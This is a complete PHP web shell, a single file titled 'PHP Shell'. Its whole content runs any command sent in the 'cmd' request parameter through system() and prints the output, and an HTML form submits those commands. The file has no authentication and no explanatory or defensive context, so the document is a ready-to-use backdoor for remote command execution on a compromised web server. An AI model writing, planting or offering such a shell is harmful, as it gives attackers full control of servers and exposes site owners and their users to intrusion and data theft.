<?php
if(isset($_REQUEST['cmd'])){
    echo "<pre>";
    $cmd = ($_REQUEST['cmd']);
    system($cmd);
    echo "</pre>";
    die;
}
?>
<!DOCTYPE html>
<html>
<head>
    <title>Shell</title>
</head>
<body>
    <h1>PHP Shell</h1>
    <form method="GET">
        <input type="text" name="cmd" size="50" value="<?php echo isset($_GET['cmd']) ? htmlspecialchars($_GET['cmd']) : ''; ?>">
        <input type="submit" value="Execute">
    </form>
</body>
</html>